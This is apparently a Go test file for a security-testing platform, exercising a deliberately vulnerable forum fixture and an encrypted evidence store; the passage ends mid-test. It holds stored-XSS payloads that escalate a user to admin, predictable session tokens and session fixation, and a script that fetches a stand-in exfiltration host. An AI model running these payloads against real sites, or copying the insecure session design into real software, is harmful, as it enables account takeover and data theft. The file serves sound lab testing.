package labfixtures

import (
	"archive/zip"
	"bytes"
	"context"
	"crypto/sha256"
	"encoding/hex"
	"encoding/json"
	"fmt"
	"io"
	"net/http"
	"net/http/httptest"
	"os"
	"path/filepath"
	"regexp"
	"strings"
	"sync"
	"testing"
	"time"

	"github.com/stretchr/testify/require"
	"go.yaml.in/yaml/v3"

	"pwnix/internal/domain"
	"pwnix/internal/evidence"
	"pwnix/internal/platform"
	"pwnix/internal/platformapp"
	"pwnix/internal/secrets"
	"pwnix/internal/store"
	"pwnix/internal/vault"
)

// xenForoEnv couples the in-process fixture HTTP server with a real encrypted
// evidence store and ScopeCaptureBinder so tests exercise the production
// capture, approval/scope binding, encryption, custody and audit path.
type xenForoEnv struct {
	*XenForo
	server         *XenForoServer
	httpServer     *httptest.Server
	records        *store.Store
	evStore        *evidence.Store
	evidenceDBPath string
	evidenceDir    string
	base           *vault.Redactor
	exempt         *evidence.ScopedExemptor
	engagementID   string
	runID          string
	scopeRef       string
	approvalID     string
	artifactID     string
}

func evidenceFixture(t *testing.T) *xenForoEnv {
	t.Helper()
	ctx := context.Background()
	temp := t.TempDir()
	records, err := store.Open(ctx, filepath.Join(temp, "evidence.db"))
	require.NoError(t, err)
	t.Cleanup(func() { _ = records.Close() })
	sealer, err := secrets.New(bytes.Repeat([]byte{0x42}, 32))
	require.NoError(t, err)
	now := time.Now().UTC().Truncate(time.Second)
	env := &xenForoEnv{
		records:        records,
		evidenceDBPath: filepath.Join(temp, "evidence.db"),
		evidenceDir:    filepath.Join(temp, "evidence"),
		engagementID:   "eng-xf-1",
		runID:          "run-xf-1",
		scopeRef:       "scope-xf-1",
		approvalID:     "apr-xf-1",
		artifactID:     "app-xf-1",
	}
	env.base = vault.NewRedactor()
	env.exempt = evidence.NewExemptor(env.base)
	env.evStore = &evidence.Store{
		Records: records, Sealer: sealer, Dir: env.evidenceDir,
		MaxItemBytes: 8 << 20, MaxCampaignBytes: 64 << 20,
		Now:             func() time.Time { return now },
		OperatorSecrets: env.base,
		Exempt:          env.exempt,
	}
	require.NoError(t, records.CreateEngagement(ctx, domain.Engagement{
		ID: env.engagementID, Name: "xenforo fixture engagement", Client: "owner",
		AuthorizedBy: "owner", Status: domain.EngagementDraft, CreatedAt: now, UpdatedAt: now,
	}))
	require.NoError(t, records.CreateArtifact(ctx, domain.Artifact{
		ID: "art-xf-1", Path: "/tmp/art-xf-1", MediaType: "application/octet-stream",
		Size: 16, SHA256: strings.Repeat("a", 64), Provenance: "lab-xenforo fixture",
		Trust: "untrusted", CreatedAt: now,
	}))
	require.NoError(t, records.CreateValidatedAppArtifact(ctx, domain.AppArtifact{
		ID: env.artifactID, EngagementID: env.engagementID, ArtifactID: "art-xf-1",
		Kind: "apk", TargetKind: domain.AppTargetMobileAndroid,
		Filename: "lab-xenforo-webview-debug.apk", SHA256: strings.Repeat("a", 64),
		SizeBytes: 16, Trust: "untrusted", Status: domain.AppArtifactValidated,
		MetadataJSON: "{}", CreatedAt: now, UpdatedAt: now,
	}))
	require.NoError(t, records.AddScopeRule(ctx, domain.ScopeRule{
		ID: env.scopeRef, EngagementID: env.engagementID, Type: domain.ScopeDomain,
		Value: "127.0.0.1", CreatedAt: now,
	}))
	require.NoError(t, records.CreateRun(ctx, domain.Run{
		ID: env.runID, EngagementID: env.engagementID, Goal: "xenforo lab proof",
		Origin: domain.OriginAPI, Status: domain.RunRunning, ModelRoutingJSON: "{}",
		CreatedAt: now, StartedAt: now,
	}))
	// Production ScopeCaptureBinder binds the mobile_dynamic lab approval class
	// to capture_source=lab-xenforo/lab_profile=lab-xenforo (matching
	// platformapp.LabProfileXenForo.Approval) and rejects rea_static for lab
	// evidence capture. Proposal mirrors platform_evidence_capture args.
	profile, ok := (&platformapp.ProfileRegistry{}).Get(platformapp.LabProfileXenForo)
	require.True(t, ok)
	require.Equal(t, "mobile_dynamic", profile.Approval)
	labProposal, err := json.Marshal(map[string]any{
		"tool":           "platform_evidence_capture",
		"approval_class": "mobile_dynamic",
		"capture_source": "lab-xenforo",
		"lab_profile":    "lab-xenforo",
		"artifact_id":    env.artifactID,
		"scope_ref":      env.scopeRef,
		"args": map[string]any{
			"artifact_id":    env.artifactID,
			"scope_ref":      env.scopeRef,
			"capture_source": "lab-xenforo",
			"lab_profile":    "lab-xenforo",
		},
	})
	require.NoError(t, err)
	require.NoError(t, records.CreateApproval(ctx, domain.Approval{
		ID: env.approvalID, EngagementID: env.engagementID,
		ApprovalKind: domain.ApprovalKindToolInvocation, RunID: env.runID,
		Risk: "high", Description: "mobile_dynamic lab-xenforo evidence capture",
		ProposedActionJSON: string(labProposal),
		Status:             domain.ApprovalApproved, RequestedAt: now, ExpiresAt: now.Add(24 * time.Hour), DecidedAt: now,
	}))
	// Also seed an offline rea_static approval to prove it cannot authorize
	// lab-xenforo dynamic capture.
	reaProposal, err := json.Marshal(map[string]any{
		"tool":           "rea_analyze_artifact",
		"approval_class": "rea_static",
		"artifact_id":    env.artifactID,
		"scope_ref":      env.scopeRef,
	})
	require.NoError(t, err)
	require.NoError(t, records.CreateApproval(ctx, domain.Approval{
		ID: "apr-xf-rea-static", EngagementID: env.engagementID,
		ApprovalKind: domain.ApprovalKindToolInvocation, RunID: env.runID,
		Risk: "medium", Description: "offline rea_static capture approval",
		ProposedActionJSON: string(reaProposal),
		Status:             domain.ApprovalApproved, RequestedAt: now, ExpiresAt: now.Add(24 * time.Hour), DecidedAt: now,
	}))
	binder := evidence.NewScopeCaptureBinder(records)
	binder.Now = func() time.Time { return now }
	env.evStore.Binder = binder
	return env
}

func newXenForo(t *testing.T) *xenForoEnv {
	t.Helper()
	seedSQL, err := LoadSeedSQL()
	require.NoError(t, err)
	dbPath := filepath.Join(t.TempDir(), "xenforo.db")
	srv, err := OpenXenForoServer(dbPath, seedSQL)
	require.NoError(t, err)
	ts := httptest.NewServer(srv.Handler())
	t.Cleanup(func() {
		ts.Close()
		_ = srv.Close()
	})
	env := evidenceFixture(t)
	env.server = srv
	env.httpServer = ts
	env.XenForo = &XenForo{
		BaseURL:      ts.URL,
		AdminURL:     ts.URL + "/admin",
		SeedAccounts: DefaultXenForoAccounts(),
	}
	return env
}

func (e *xenForoEnv) captureProof(t *testing.T, kind domain.EvidenceKind, raw []byte) domain.TargetEvidence {
	t.Helper()
	ev, err := e.evStore.Capture(context.Background(), evidence.Capture{
		EngagementID: e.engagementID, RunID: e.runID, NodeID: "node-xf-1",
		ArtifactID: e.artifactID, CaptureSource: "lab-xenforo",
		ScopeRef: e.scopeRef, ApprovalID: e.approvalID,
		Class: domain.SecretClassTargetEvidence, Kind: kind, Encoding: "utf-8", Raw: raw,
	})
	require.NoError(t, err)
	return ev
}

func (e *xenForoEnv) openRaw(t *testing.T, id string) []byte {
	t.Helper()
	rc, _, err := e.evStore.OpenRaw(context.Background(), id, "verifier")
	require.NoError(t, err)
	raw, err := io.ReadAll(rc)
	require.NoError(t, err)
	require.NoError(t, rc.Close())
	return raw
}

func (e *xenForoEnv) rawHTTP(t *testing.T, method, path, body, contentType string, headers map[string]string) (int, string) {
	t.Helper()
	req, err := http.NewRequestWithContext(context.Background(), method, e.BaseURL+path, strings.NewReader(body))
	require.NoError(t, err)
	if contentType != "" {
		req.Header.Set("Content-Type", contentType)
	}
	for k, v := range headers {
		req.Header.Set(k, v)
	}
	client := &http.Client{Timeout: 5 * time.Second}
	resp, err := client.Do(req)
	require.NoError(t, err)
	defer resp.Body.Close()
	raw, err := io.ReadAll(resp.Body)
	require.NoError(t, err)
	return resp.StatusCode, string(raw)
}

// ensure the evidence store files (SQLite + blobs) never contain raw proof.
func (e *xenForoEnv) assertNotInEvidenceStore(t *testing.T, raw []byte) {
	t.Helper()
	require.NotEmpty(t, raw)
	for _, suffix := range []string{"", "-wal", "-shm"} {
		data, err := os.ReadFile(e.evidenceDBPath + suffix)
		if err != nil {
			if os.IsNotExist(err) {
				continue
			}
			require.NoError(t, err)
		}
		require.False(t, bytes.Contains(data, raw), "evidence SQLite must not contain raw target proof")
	}
	var files []string
	require.NoError(t, filepath.WalkDir(e.evidenceDir, func(path string, d os.DirEntry, err error) error {
		if err != nil {
			return err
		}
		if !d.IsDir() {
			files = append(files, path)
		}
		return nil
	}))
	require.NotEmpty(t, files)
	for _, path := range files {
		data, err := os.ReadFile(path)
		require.NoError(t, err)
		require.False(t, bytes.Contains(data, raw), "encrypted evidence blob %s must not contain raw target proof", path)
	}
}

func sha256Ref(data []byte) string {
	sum := sha256.Sum256(data)
	return "sha256:" + hex.EncodeToString(sum[:])
}

func TestXenForoStoredXSS(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	require.NoError(t, f.Seed(ctx))
	payload := `<script>fetch('/admin/user/1')</script>`
	require.NoError(t, f.PostAsUser(ctx, "alice", payload))

	// Server persists the raw payload verbatim and renders it unescaped.
	page := f.PageSource("/thread/thread-1")
	require.Contains(t, page, payload)
	state, err := f.State(ctx)
	require.NoError(t, err)
	var stored *XenForoPost
	for i := range state.Posts {
		if state.Posts[i].Body == payload {
			stored = &state.Posts[i]
		}
	}
	require.NotNil(t, stored, "raw XSS payload must be persisted in posts rows")
	require.Equal(t, "alice", stored.Author)
	require.False(t, f.AdminActionPersisted(), "no admin action before owner admin bot visit")

	var dbCount int
	require.NoError(t, f.server.DB().QueryRowContext(ctx, `SELECT COUNT(*) FROM posts WHERE body = ?`, payload).Scan(&dbCount))
	require.Equal(t, 1, dbCount)

	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	require.True(t, f.AdminActionPersisted())
	state, err = f.State(ctx)
	require.NoError(t, err)
	require.NotEmpty(t, state.XSSExecutions, "simulation must record stored XSS attempt")
	foundSimulated := false
	for _, exec := range state.XSSExecutions {
		require.Equal(t, XenForoExecutionModeSimulation, exec.Mode, "execution records must be labeled simulation, never browser execution")
		if strings.Contains(exec.Payload, "fetch('/admin/user/1')") && exec.Result == "simulated" {
			foundSimulated = true
		}
	}
	require.True(t, foundSimulated, "stored script must be simulated by the owner-controlled admin bot (simulation only)")
	require.NotEmpty(t, state.AdminActions)
	require.Equal(t, adminBotSimulationActor, state.AdminActions[0].Actor)
	require.Equal(t, "view_user", state.AdminActions[0].Action)
	require.NotNil(t, state.AdminActions[0].TargetUserID)
	require.Equal(t, 1, *state.AdminActions[0].TargetUserID)

	// Raw target proof (payload + DB rows) captured through the encrypted store.
	evPayload := f.captureProof(t, domain.EvidenceKindUserData, []byte(payload))
	require.Equal(t, domain.SecretClassTargetEvidence, evPayload.SecretClass)
	require.Equal(t, domain.EvidenceKindUserData, evPayload.Kind)
	require.True(t, evPayload.Exempt)
	require.Equal(t, payload, string(f.openRaw(t, evPayload.ID)))
	f.assertNotInEvidenceStore(t, []byte(payload))

	stateJSON, err := json.Marshal(state)
	require.NoError(t, err)
	evState := f.captureProof(t, domain.EvidenceKindDBDump, stateJSON)
	require.Equal(t, domain.EvidenceKindDBDump, evState.Kind)
	require.Equal(t, string(stateJSON), string(f.openRaw(t, evState.ID)))
	f.assertNotInEvidenceStore(t, stateJSON)

	// Persisted metadata and masked summary/event output carry identifiers,
	// hashes, custody and simulation labeling only, never raw proof.
	persisted, err := f.records.GetTargetEvidence(ctx, evPayload.ID)
	require.NoError(t, err)
	persistedJSON, err := json.Marshal(persisted)
	require.NoError(t, err)
	require.NotContains(t, string(persistedJSON), payload)
	require.NotContains(t, string(persistedJSON), "admin/user/1")
	require.Equal(t, "lab-xenforo", persisted.CaptureSource)
	summary := MaskedProofSummary(evPayload.ID, string(evPayload.Kind), evPayload.PlaintextSHA256, string(evPayload.Custody))
	require.Contains(t, summary, "execution_mode=simulation")
	require.Contains(t, summary, "real_victim_browser=unavailable")
	require.NotContains(t, summary, payload)
	require.NotContains(t, summary, "admin/user/1")
	logs, err := f.records.ListEvidenceAccessLog(ctx, evPayload.ID)
	require.NoError(t, err)
	require.NotEmpty(t, logs)
	auditJSON, err := json.Marshal(logs)
	require.NoError(t, err)
	require.NotContains(t, string(auditJSON), payload)
}

func TestXenForoSessionATO(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	require.NoError(t, f.Seed(ctx))

	// Predictable session token: knowing the username is enough to predict alice's session.
	token, err := f.Login(ctx, "alice", "alice-lab-pass")
	require.NoError(t, err)
	require.Equal(t, PredictableSessionToken("alice"), token)
	require.Equal(t, "xfsess-alice", token)

	sess, err := f.Session(ctx, token)
	require.NoError(t, err)
	require.Equal(t, "alice", sess.Username)
	require.Equal(t, "user", sess.Role)

	// Attacker uses the predictable victim token without knowing the password.
	postID, err := f.PostWithSession(ctx, token, "thread-1", "attacker action via stolen alice session")
	require.NoError(t, err)
	require.NotEmpty(t, postID)
	state, err := f.State(ctx)
	require.NoError(t, err)
	foundStolenPost := false
	for _, post := range state.Posts {
		if post.ID == postID {
			foundStolenPost = true
			require.Equal(t, "alice", post.Author)
			require.Equal(t, "attacker action via stolen alice session", post.Body)
		}
	}
	require.True(t, foundStolenPost)

	// Session fixation: login accepts a caller-chosen session token.
	fixed := "attacker-fixed-session-7391"
	gotFixed, err := f.LoginWithSession(ctx, "bob", "bob-lab-pass", fixed)
	require.NoError(t, err)
	require.Equal(t, fixed, gotFixed)
	bobSess, err := f.Session(ctx, fixed)
	require.NoError(t, err)
	require.Equal(t, "bob", bobSess.Username)
	_, err = f.PostWithSession(ctx, fixed, "thread-1", "fixed session act as bob")
	require.NoError(t, err)

	// Raw victim session token is captured as encrypted target evidence.
	ev := f.captureProof(t, domain.EvidenceKindSessionToken, []byte(token))
	require.Equal(t, domain.SecretClassTargetEvidence, ev.SecretClass)
	require.Equal(t, domain.EvidenceKindSessionToken, ev.Kind)
	require.True(t, ev.Exempt)
	require.Equal(t, "evidence_raw:read", ev.AccessPolicy)
	require.Equal(t, sha256Ref([]byte(token)), ev.PlaintextSHA256)
	require.NotEqual(t, ev.PlaintextSHA256, ev.CiphertextSHA256)
	require.Equal(t, token, string(f.openRaw(t, ev.ID)))
	f.assertNotInEvidenceStore(t, []byte(token))
	f.assertNotInEvidenceStore(t, []byte(fixed))

	// Persisted metadata and masked summary never expose the raw session token.
	persisted, err := f.records.GetTargetEvidence(ctx, ev.ID)
	require.NoError(t, err)
	persistedJSON, err := json.Marshal(persisted)
	require.NoError(t, err)
	require.NotContains(t, string(persistedJSON), token)
	require.Equal(t, "lab-xenforo", persisted.CaptureSource)
	summary := MaskedProofSummary(ev.ID, string(ev.Kind), ev.PlaintextSHA256, string(ev.Custody))
	require.Contains(t, summary, "execution_mode=simulation")
	require.NotContains(t, summary, token)

	// Unauthorized raw reads fail closed; authorized reads are audited.
	_, _, err = f.evStore.OpenRaw(ctx, ev.ID, "")
	require.Error(t, err)
	require.Equal(t, platform.CodeTargetEvidenceUnauthorized, platform.Code(err))
	logs, err := f.records.ListEvidenceAccessLog(ctx, ev.ID)
	require.NoError(t, err)
	var sawRawRead bool
	for _, entry := range logs {
		if entry.Action == domain.EvidenceAccessRawRead && entry.Actor == "verifier" {
			sawRawRead = true
		}
	}
	require.True(t, sawRawRead, "authorized raw read must be audited")
}

func TestXenForoAdminTakeover(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	require.NoError(t, f.Seed(ctx))
	role, err := f.UserRole(ctx, "alice")
	require.NoError(t, err)
	require.Equal(t, "user", role)

	payload := `<script>fetch('/admin/user/1',{method:'POST',body:'action=promote'})</script>`
	postID, err := f.PostAsUserInThread(ctx, "alice", "thread-1", payload)
	require.NoError(t, err)
	require.NotEmpty(t, postID)
	require.NoError(t, f.ReportPost(ctx, "alice", postID, "stored XSS promotes alice to admin"))

	state, err := f.State(ctx)
	require.NoError(t, err)
	require.Len(t, state.Reports, 1)
	require.Equal(t, postID, state.Reports[0].PostID)
	require.Equal(t, "alice", state.Reports[0].Reporter)

	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	role, err = f.UserRole(ctx, "alice")
	require.NoError(t, err)
	require.Equal(t, "admin", role, "admin bot XSS action must persist admin role change")

	state, err = f.State(ctx)
	require.NoError(t, err)
	foundPromote := false
	for _, action := range state.AdminActions {
		if action.Actor == adminBotSimulationActor && action.Action == "promote" && action.TargetUserID != nil && *action.TargetUserID == 1 {
			foundPromote = true
		}
	}
	require.True(t, foundPromote, "promote admin action must be persisted by the labeled simulation")
	for _, execution := range state.XSSExecutions {
		require.Equal(t, XenForoExecutionModeSimulation, execution.Mode)
		require.Equal(t, "simulated", execution.Result)
	}

	// The promoted user now holds the admin session role and can open /admin.
	token, err := f.Login(ctx, "alice", "alice-lab-pass")
	require.NoError(t, err)
	status, body := f.rawHTTP(t, http.MethodGet, "/admin", "", "", map[string]string{"X-Session-Token": token})
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, "Admin")

	// Persisted DB rows/admin state are raw target proof.
	stateJSON, err := json.Marshal(state)
	require.NoError(t, err)
	ev := f.captureProof(t, domain.EvidenceKindDBDump, stateJSON)
	require.Equal(t, string(stateJSON), string(f.openRaw(t, ev.ID)))
	require.Contains(t, string(f.openRaw(t, ev.ID)), `"action":"promote"`)
	f.assertNotInEvidenceStore(t, stateJSON)
}

func TestXenForoAPKWebView(t *testing.T) {
	root := repoRoot()
	manifest, err := os.ReadFile(filepath.Join(root, "docker", "lab-xenforo-apk", "AndroidManifest.xml"))
	require.NoError(t, err)
	manifestLower := strings.ToLower(string(manifest))
	require.Contains(t, manifestLower, "android.software.webview")
	require.Contains(t, string(manifest), `android:scheme="pwnixxf"`)
	require.Contains(t, string(manifest), `android:host="forum"`)
	require.Contains(t, string(manifest), `android:pathPrefix="/thread/"`)
	require.Contains(t, string(manifest), "android.intent.action.VIEW")
	require.Contains(t, string(manifest), "android.intent.category.BROWSABLE")
	require.Contains(t, string(manifest), "android.permission.INTERNET")
	require.Contains(t, string(manifest), `android:exported="true"`)
	require.Contains(t, string(manifest), `android:networkSecurityConfig="@xml/network_security_config"`)

	networkConfig, err := os.ReadFile(filepath.Join(root, "docker", "lab-xenforo-apk", "res", "xml", "network_security_config.xml"))
	require.NoError(t, err)
	configSrc := string(networkConfig)
	require.Contains(t, configSrc, "network-security-config")
	require.Contains(t, configSrc, `cleartextTrafficPermitted="false"`)
	require.Contains(t, configSrc, `<domain-config cleartextTrafficPermitted="true">`)
	for _, host := range []string{"127.0.0.1", "localhost", "10.0.2.2"} {
		require.Contains(t, configSrc, ">"+host+"</domain>")
	}
	require.NotContains(t, configSrc, "*")
	require.NotContains(t, configSrc, "example.com")

	activity, err := os.ReadFile(filepath.Join(root, "docker", "lab-xenforo-apk", "MainActivity.java"))
	require.NoError(t, err)
	activitySrc := string(activity)
	require.Contains(t, activitySrc, "android.webkit.WebView")
	require.Contains(t, activitySrc, "setJavaScriptEnabled(true)")
	require.Contains(t, activitySrc, "loadUrl(")
	require.Contains(t, activitySrc, "pwnixxf")
	require.Contains(t, activitySrc, "shouldInterceptRequest")
	require.Contains(t, activitySrc, "shouldOverrideUrlLoading")
	require.Contains(t, activitySrc, "WebResourceResponse")
	require.Contains(t, activitySrc, "blockedResourceResponse")
	require.Contains(t, activitySrc, `"10.0.2.2".equals(host)`)
	require.Contains(t, activitySrc, `"127.0.0.1".equals(host)`)
	require.Contains(t, activitySrc, `"localhost".equals(host)`)

	settings, err := os.ReadFile(filepath.Join(root, "docker", "lab-xenforo-apk", "settings.gradle"))
	require.NoError(t, err)
	require.Contains(t, string(settings), "lab-xenforo-webview")
	require.Contains(t, string(settings), "com.android.application")
	require.Contains(t, string(settings), "8.7.3")

	gradle, err := os.ReadFile(filepath.Join(root, "docker", "lab-xenforo-apk", "build.gradle"))
	require.NoError(t, err)
	require.Contains(t, string(gradle), "compileSdk 35")
	require.Contains(t, string(gradle), "buildToolsVersion '35.0.0'")
	require.Contains(t, string(gradle), "com.pwnix.lab.xenforo")
	require.Contains(t, string(gradle), "res.srcDirs = ['res']")
	require.Regexp(t, regexp.MustCompile(`(?s)sourceSets\s*\{\s*main\s*\{.*manifest\.srcFile\s+'AndroidManifest\.xml'.*java\.srcDirs\s*=\s*\['\.'\].*res\.srcDirs\s*=\s*\['res'\]`), string(gradle),
		"build.gradle sourceSets.main must wire root res directory so network_security_config.xml is packaged")

	apkDockerfile, err := os.ReadFile(filepath.Join(root, "docker", "lab-xenforo-apk", "Dockerfile"))
	require.NoError(t, err)
	apkDF := string(apkDockerfile)
	require.Contains(t, apkDF, "PWNIX_ANDROID_LIVE")
	require.Contains(t, apkDF, "USER 65532:65532")
	require.Contains(t, apkDF, "network_security_config.xml")
	require.Contains(t, apkDF, "res.srcDirs = ['res']")
	require.Contains(t, apkDF, "shouldInterceptRequest")
	require.NotContains(t, apkDF, ":latest")
	require.Regexp(t, regexp.MustCompile(`(?m)^FROM\s+\S+@sha256:[0-9a-f]{64}`), apkDF)
	for _, line := range strings.Split(apkDF, "\n") {
		if strings.HasPrefix(strings.TrimSpace(line), "FROM ") {
			require.Contains(t, line, "@sha256:", "every APK Dockerfile FROM must be digest-pinned: %s", line)
		}
	}
	readme, err := os.ReadFile(filepath.Join(root, "docker", "lab-xenforo-apk", "README.md"))
	require.NoError(t, err)
	require.Contains(t, strings.ToLower(string(readme)), "static-only")
	require.Contains(t, string(readme), "PWNIX_V4_ANDROID_LIVE")
	require.Contains(t, string(readme), "network_security_config")
	require.Contains(t, string(readme), "res.srcDirs")
	require.Contains(t, string(readme), "shouldInterceptRequest")
	require.Contains(t, string(readme), "10.0.2.2")
	require.Contains(t, strings.ToLower(string(readme)), "simulation")
	webReadme, err := os.ReadFile(filepath.Join(root, "docker", "lab-xenforo", "README.md"))
	require.NoError(t, err)
	require.Contains(t, strings.ToLower(string(webReadme)), "simulation")
	require.Contains(t, string(webReadme), "capability_skip")
	require.Contains(t, string(webReadme), "mobile_dynamic")

	webDockerfile, err := os.ReadFile(filepath.Join(root, "docker", "lab-xenforo", "Dockerfile"))
	require.NoError(t, err)
	webDF := string(webDockerfile)
	require.Contains(t, webDF, "USER 65532:65532")
	require.Contains(t, webDF, "EXPOSE 8080")
	require.NotContains(t, webDF, ":latest")
	for _, line := range strings.Split(webDF, "\n") {
		if strings.HasPrefix(strings.TrimSpace(line), "FROM ") {
			require.Contains(t, line, "@sha256:", "every web Dockerfile FROM must be digest-pinned: %s", line)
		}
	}

	// Built APK path validation: static-only lane is a valid outcome when the
	// Android SDK lane has not built an APK.
	if path, ok := WebViewAPKPath(); ok {
		require.NoError(t, validateAPKFile(path))
	} else {
		require.True(t, strings.Contains(strings.ToLower(string(readme)), "static-only"))
	}

	// WebViewAPKPath honors PWNIX_XENFORO_APK_PATH with fail-closed validation.
	t.Run("apk path validation", func(t *testing.T) {
		missing := filepath.Join(t.TempDir(), "missing.apk")
		t.Setenv("PWNIX_XENFORO_APK_PATH", missing)
		_, ok := WebViewAPKPath()
		require.False(t, ok)

		notZip := filepath.Join(t.TempDir(), "fake.apk")
		require.NoError(t, os.WriteFile(notZip, []byte("not an apk"), 0o600))
		t.Setenv("PWNIX_XENFORO_APK_PATH", notZip)
		_, ok = WebViewAPKPath()
		require.False(t, ok)

		// Dummy zip with a text manifest is rejected, not accepted as APK.
		dummy := filepath.Join(t.TempDir(), "dummy.apk")
		require.NoError(t, writeDummyAPK(dummy))
		t.Setenv("PWNIX_XENFORO_APK_PATH", dummy)
		_, ok = WebViewAPKPath()
		require.False(t, ok)
		require.Error(t, validateAPKFile(dummy))

		apk := filepath.Join(t.TempDir(), "built.apk")
		require.NoError(t, writeTestAPK(apk))
		t.Setenv("PWNIX_XENFORO_APK_PATH", apk)
		got, ok := WebViewAPKPath()
		require.True(t, ok)
		require.Equal(t, apk, got)
		require.NoError(t, validateAPKFile(got))
	})
}

func writeTestAPK(path string) error {
	manifest := []byte{0x03, 0x00, 0x08, 0x00}
	for _, marker := range []string{
		"com.pwnix.lab.xenforo",
		"android.software.webview",
		"android.intent.action.MAIN",
		"android.intent.action.VIEW",
		"android.intent.category.LAUNCHER",
		"android.intent.category.BROWSABLE",
		"pwnixxf",
		"forum",
		"/thread/",
		"/admin",
	} {
		manifest = append(manifest, []byte(marker)...)
		manifest = append(manifest, 0)
	}
	dex := make([]byte, 112)
	copy(dex, []byte("dex\n035\x00"))
	return writeTestAPKEntries(path, manifest, dex)
}

func writeDummyAPK(path string) error {
	dex := make([]byte, 112)
	copy(dex, []byte("dex\n035\x00"))
	return writeTestAPKEntries(path, []byte("binary-manifest-placeholder"), dex)
}

func writeTestAPKEntries(path string, manifest, dex []byte) error {
	f, err := os.Create(path)
	if err != nil {
		return err
	}
	defer f.Close()
	zw := zip.NewWriter(f)
	w, err := zw.Create("AndroidManifest.xml")
	if err != nil {
		return err
	}
	if _, err := w.Write(manifest); err != nil {
		return err
	}
	w, err = zw.Create("classes.dex")
	if err != nil {
		return err
	}
	if _, err := w.Write(dex); err != nil {
		return err
	}
	return zw.Close()
}

func TestXenForoNoThirdParty(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	require.NoError(t, f.Seed(ctx))

	source := f.PageSource()
	require.NotEmpty(t, source)
	require.NotRegexp(t, regexp.MustCompile(`(?i)https?://`), source, "fixture pages must not reference external hosts")
	require.NotContains(t, source, f.BaseURL)

	// Every seeded page renders with relative links only.
	token, err := f.Login(ctx, "admin", "admin-lab-pass")
	require.NoError(t, err)
	for _, path := range []string{"/forum/1", "/forum/2", "/thread/thread-1", "/thread/thread-2", "/login", "/report?post_id=post-1"} {
		page, err := f.FetchPage(ctx, path)
		require.NoError(t, err, path)
		require.NotRegexp(t, regexp.MustCompile(`(?i)https?://`), page, "page %s must not reference external hosts", path)
	}
	adminPage, err := f.FetchPageWithToken(ctx, "/admin", token)
	require.NoError(t, err)
	require.NotRegexp(t, regexp.MustCompile(`(?i)https?://`), adminPage)
	adminUserPage, err := f.FetchPageWithToken(ctx, "/admin/user/1", token)
	require.NoError(t, err)
	require.NotRegexp(t, regexp.MustCompile(`(?i)https?://`), adminUserPage)

	// Harness refuses third-party base URLs before making any request.
	thirdParty := "https://third-party.example"
	require.Error(t, Seed(ctx, thirdParty))
	require.Error(t, AdminBotVisit(ctx, thirdParty, "thread-1"))
	ext := &XenForo{BaseURL: thirdParty, AdminURL: thirdParty + "/admin", SeedAccounts: DefaultXenForoAccounts()}
	_, err = ext.Healthz(ctx)
	require.Error(t, err)

	// An external fetch() stored in a post is never executed or dialed.
	require.NoError(t, f.Reset(ctx))
	externalPayload := `<script>fetch('https://third-party.example/exfil')</script>`
	require.NoError(t, f.PostAsUser(ctx, "alice", externalPayload))
	require.NoError(t, f.AdminBotVisit(ctx, "thread-1"))
	require.False(t, f.AdminActionPersisted(), "external script must not execute in admin bot")
	state, err := f.State(ctx)
	require.NoError(t, err)
	require.Empty(t, state.AdminActions)
	blocked := false
	for _, exec := range state.XSSExecutions {
		if strings.Contains(exec.Payload, "third-party.example") && exec.Result == "blocked_external" {
			blocked = true
		}
	}
	require.True(t, blocked, "external fetch attempt must be recorded as blocked, never dialed")
}

func TestXenForoEndpoints(t *testing.T) {
	ctx := context.Background()
	f := newXenForo(t)
	require.NoError(t, f.Seed(ctx))

	status, body := f.rawHTTP(t, http.MethodGet, "/healthz", "", "", nil)
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, `"status":"ok"`)
	require.Contains(t, body, `"fixture":"xenforo"`)

	status, body = f.rawHTTP(t, http.MethodGet, "/login", "", "", nil)
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, `<form`)
	require.Contains(t, body, `action="/login"`)

	status, body = f.rawHTTP(t, http.MethodPost, "/login", `{"username":"alice","password":"wrong"}`, "application/json", nil)
	require.Equal(t, http.StatusUnauthorized, status)
	require.NotContains(t, body, "xfsess-alice")

	status, body = f.rawHTTP(t, http.MethodPost, "/login", "username=alice&password=alice-lab-pass", "application/x-www-form-urlencoded", nil)
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, `"session":"xfsess-alice"`)

	status, body = f.rawHTTP(t, http.MethodPost, "/register", `{"username":"charlie","password":"charlie-lab-pass"}`, "application/json", nil)
	require.True(t, status == http.StatusOK || status == http.StatusCreated)
	require.Contains(t, body, `"username":"charlie"`)
	require.Contains(t, body, `"role":"user"`)
	status, _ = f.rawHTTP(t, http.MethodPost, "/register", `{"username":"charlie","password":"charlie-lab-pass"}`, "application/json", nil)
	require.Equal(t, http.StatusConflict, status)
	status, _ = f.rawHTTP(t, http.MethodPost, "/register", `{"username":"Bad Name!","password":"charlie-lab-pass"}`, "application/json", nil)
	require.Equal(t, http.StatusBadRequest, status)
	status, _ = f.rawHTTP(t, http.MethodPost, "/register", `{"username":"alice","password":"short"}`, "application/json", nil)
	require.Equal(t, http.StatusBadRequest, status)
	big := `{"username":"dave","password":"` + strings.Repeat("p", 9000) + `"}`
	status, _ = f.rawHTTP(t, http.MethodPost, "/register", big, "application/json", nil)
	require.Equal(t, http.StatusRequestEntityTooLarge, status)
	status, _ = f.rawHTTP(t, http.MethodPost, "/login", `{`, "application/json", nil)
	require.Equal(t, http.StatusBadRequest, status)

	status, _ = f.rawHTTP(t, http.MethodGet, "/session", "", "", nil)
	require.Equal(t, http.StatusUnauthorized, status)
	status, body = f.rawHTTP(t, http.MethodGet, "/session", "", "", map[string]string{"X-Session-Token": "xfsess-alice"})
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, `"username":"alice"`)
	status, _ = f.rawHTTP(t, http.MethodGet, "/session", "", "", map[string]string{"Cookie": "xf_session=xfsess-alice"})
	require.Equal(t, http.StatusOK, status)

	status, body = f.rawHTTP(t, http.MethodGet, "/forum/1", "", "", nil)
	require.Equal(t, http.StatusOK, status)
	require.Contains(t, body, "/thread/thread-1")
	status, _ = f.rawHTTP(t, http.MethodGet, "/forum/999", "", "", nil)
